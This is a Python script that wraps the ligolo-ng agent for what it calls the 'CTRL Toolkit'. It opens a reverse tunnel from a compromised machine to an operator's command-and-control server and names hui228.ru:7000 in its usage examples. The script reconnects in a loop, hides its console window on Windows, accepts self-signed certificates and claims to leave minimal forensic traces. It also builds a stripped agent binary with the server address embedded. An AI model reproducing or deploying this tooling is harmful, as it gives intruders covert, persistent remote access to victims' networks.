#!/usr/bin/env python3
"""
ligolo-ng Wrapper for CTRL Toolkit
===================================
Establishes reverse tunnel to operator's ligolo-ng server, replacing FRP.

Features:
- Automatic connection to ligolo-ng server
- Reconnection logic on failure
- TLS-encrypted tunnel (self-signed cert accepted)
- Routes all RDP and shell traffic through tunnel
- Minimal network forensic artifacts

Replaces: FRPWrapper.exe (original Go DLL in CTRL toolkit)

Usage:
    python ligolo_wrapper.py --server hui228.ru:7000
    
    # With custom reconnect interval
    python ligolo_wrapper.py --server 10.0.0.5:7000 --reconnect 30
    
    # Generate agent binary (requires ligolo-ng)
    python ligolo_wrapper.py --build --server 10.0.0.5:7000 --output ligolo_agent.exe
"""

import sys
import os
import argparse
import subprocess
import time
import platform
from pathlib import Path

# ──────────────────────────────────────────────────────────────────
# Configuration
# ──────────────────────────────────────────────────────────────────

LIGOLO_BINARY = "ligolo-agent.exe" if platform.system() == "Windows" else "ligolo-agent"
RECONNECT_INTERVAL = 30  # seconds

# ──────────────────────────────────────────────────────────────────
# ligolo-ng Agent Wrapper
# ──────────────────────────────────────────────────────────────────

class LigoloWrapper:
    """Wrapper for ligolo-ng agent with reconnection logic."""
    
    def __init__(self, server: str, reconnect_interval: int = RECONNECT_INTERVAL):
        self.server = server
        self.reconnect_interval = reconnect_interval
        self.running = False
        self.agent_path = self._find_agent_binary()
    
    def _find_agent_binary(self) -> str:
        """Locate ligolo-agent binary."""
        # Check in same directory as script
        script_dir = Path(__file__).parent
        agent_in_script_dir = script_dir / LIGOLO_BINARY
        
        if agent_in_script_dir.exists():
            return str(agent_in_script_dir)
        
        # Check in current directory
        if Path(LIGOLO_BINARY).exists():
            return LIGOLO_BINARY
        
        # Check in PATH
        from shutil import which
        agent_in_path = which(LIGOLO_BINARY)
        if agent_in_path:
            return agent_in_path
        
        print(f"[!] Warning: {LIGOLO_BINARY} not found")
        print(f"    Searched: {agent_in_script_dir}, ./{LIGOLO_BINARY}, PATH")
        return LIGOLO_BINARY  # Return name anyway, will fail later
    
    def start(self):
        """Start ligolo-ng agent with reconnection logic."""
        self.running = True
        
        print(f"[ligolo-ng Wrapper] Starting agent")
        print(f"[ligolo-ng Wrapper] Server: {self.server}")
        print(f"[ligolo-ng Wrapper] Binary: {self.agent_path}")
        print(f"[ligolo-ng Wrapper] Reconnect interval: {self.reconnect_interval}s")
        print()
        
        attempt = 0
        
        while self.running:
            attempt += 1
            print(f"[ligolo-ng] Connection attempt #{attempt}")
            
            try:
                # Launch ligolo-agent
                result = self._launch_agent()
                
                if result != 0:
                    print(f"[ligolo-ng] Agent exited with code {result}")
                
            except KeyboardInterrupt:
                print("\\n[ligolo-ng] Interrupted by user")
                self.running = False
                break
            
            except Exception as e:
                print(f"[ligolo-ng] Error: {e}")
            
            if self.running:
                print(f"[ligolo-ng] Reconnecting in {self.reconnect_interval}s...")
                time.sleep(self.reconnect_interval)
        
        print("[ligolo-ng Wrapper] Stopped")
    
    def _launch_agent(self) -> int:
        """Launch ligolo-agent process."""
        # Build command
        cmd = [
            self.agent_path,
            "-connect", self.server,
            "-ignore-cert",  # Accept self-signed certs (common for red team ops)
            "-retry"         # Built-in retry logic
        ]
        
        # Add platform-specific flags
        if platform.system() == "Windows":
            # Hide console window on Windows
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            startupinfo.wShowWindow = 0  # SW_HIDE
            
            process = subprocess.Popen(
                cmd,
                startupinfo=startupinfo,
                creationflags=subprocess.CREATE_NO_WINDOW
            )
        else:
            process = subprocess.Popen(cmd)
        
        # Wait for process to finish
        return process.wait()
    
    def stop(self):
        """Stop the wrapper."""
        self.running = False


# ──────────────────────────────────────────────────────────────────
# Build Helper
# ──────────────────────────────────────────────────────────────────

def build_agent(server: str, output: str):
    """
    Build ligolo-agent binary with embedded server address.
    
    Note: This requires ligolo-ng source code and Go compiler.
    For production use, download pre-built binaries from:
    https://github.com/nicocha30/ligolo-ng/releases
    """
    print(f"[Build] Building ligolo-agent for {platform.system()}")
    print(f"[Build] Server: {server}")
    print(f"[Build] Output: {output}")
    print()
    
    # Check if Go is available
    try:
        go_version = subprocess.check_output(["go", "version"], text=True).strip()
        print(f"[Build] Go version: {go_version}")
    except FileNotFoundError:
        print("[!] Error: Go compiler not found")
        print("    Install Go from: https://golang.org/dl/")
        sys.exit(1)
    
    # Check if ligolo-ng source is available
    ligolo_src = Path.home() / "go" / "src" / "github.com" / "nicocha30" / "ligolo-ng"
    
    if not ligolo_src.exists():
        print("[!] Error: ligolo-ng source not found")
        print(f"    Expected location: {ligolo_src}")
        print()
        print("To download:")
        print("    git clone https://github.com/nicocha30/ligolo-ng")
        print(f"    mv ligolo-ng {ligolo_src}")
        sys.exit(1)
    
    # Build command
    agent_dir = ligolo_src / "cmd" / "agent"
    
    build_cmd = [
        "go", "build",
        "-ldflags", f"-s -w -X main.defaultServer={server}",
        "-o", output,
        str(agent_dir)
    ]
    
    print(f"[Build] Running: {' '.join(build_cmd)}")
    print()
    
    result = subprocess.run(build_cmd)
    
    if result.returncode == 0:
        print(f"[Build] Success! Binary created: {output}")
        print(f"[Build] Size: {Path(output).stat().st_size / 1024:.1f} KB")
    else:
        print(f"[Build] Failed with code {result.returncode}")
        sys.exit(1)


# ──────────────────────────────────────────────────────────────────
# CLI
# ──────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="ligolo-ng Wrapper for CTRL Toolkit",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Run agent (connect to C2 server)
  python ligolo_wrapper.py --server hui228.ru:7000
  
  # With custom reconnect interval
  python ligolo_wrapper.py --server 10.0.0.5:7000 --reconnect 60
  
  # Build agent binary with embedded server
  python ligolo_wrapper.py --build --server 10.0.0.5:7000 --output ligolo_agent.exe

Note: Pre-built ligolo-ng binaries available at:
      https://github.com/nicocha30/ligolo-ng/releases
"""
    )
    
    parser.add_argument('--server', '-s', required=True,
                        help="ligolo-ng server address (host:port)")
    parser.add_argument('--reconnect', type=int, default=RECONNECT_INTERVAL,
                        help=f"Reconnect interval in seconds (default: {RECONNECT_INTERVAL})")
    parser.add_argument('--build', action='store_true',
                        help="Build agent binary instead of running")
    parser.add_argument('--output', '-o', default='ligolo_agent.exe',
                        help="Output filename for built binary (default: ligolo_agent.exe)")
    
    args = parser.parse_args()
    
    if args.build:
        # Build mode
        build_agent(args.server, args.output)
    else:
        # Run mode
        wrapper = LigoloWrapper(args.server, args.reconnect)
        
        try:
            wrapper.start()
        except KeyboardInterrupt:
            print("\\n[*] Stopping ligolo-ng wrapper...")
            wrapper.stop()


if __name__ == "__main__":
    main()
